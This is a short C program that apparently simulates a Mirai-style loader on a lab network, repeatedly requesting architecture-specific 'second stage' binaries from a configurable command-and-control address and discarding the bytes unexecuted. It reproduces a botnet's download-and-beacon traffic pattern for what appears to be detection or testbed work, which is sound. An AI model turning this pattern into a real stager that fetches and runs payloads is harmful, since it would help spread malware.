/* mt_download — fetches a "second stage" file from the twin's C2 web server
 * over plain HTTP (as Mirai loaders do), then beacons. The file is random
 * filler bytes served by the C2 stub and is discarded, never executed. */
#include "mt_common.h"

static long http_get(const char *ip, const char *path) {
    int fd = mt_connect(ip, 80, 1500);
    if (fd < 0) return -1;
    char req[256];
    snprintf(req, sizeof req, "GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: wget\r\n\r\n", path, ip);
    send(fd, req, strlen(req), 0);
    char buf[4096]; long total = 0; ssize_t r;
    while ((r = recv(fd, buf, sizeof buf, 0)) > 0) total += r;
    close(fd);
    return total;
}

int main(void) {
    int duration = mt_env_int("MT_DURATION", 30);
    const char *c2 = mt_env_str("MT_C2", "172.30.0.66");
    const char *paths[] = {"/bins/mt.arm7", "/bins/mt.mips", "/bins/mt.x86"};
    double end = mt_now() + duration;
    int i = 0;
    while (mt_now() < end) {
        long n = http_get(c2, paths[i % 3]);
        printf("[download] %s -> %ld bytes\n", paths[i % 3], n); fflush(stdout);
        i++;
        mt_sleep_ms(4000);
    }
    return 0;
}
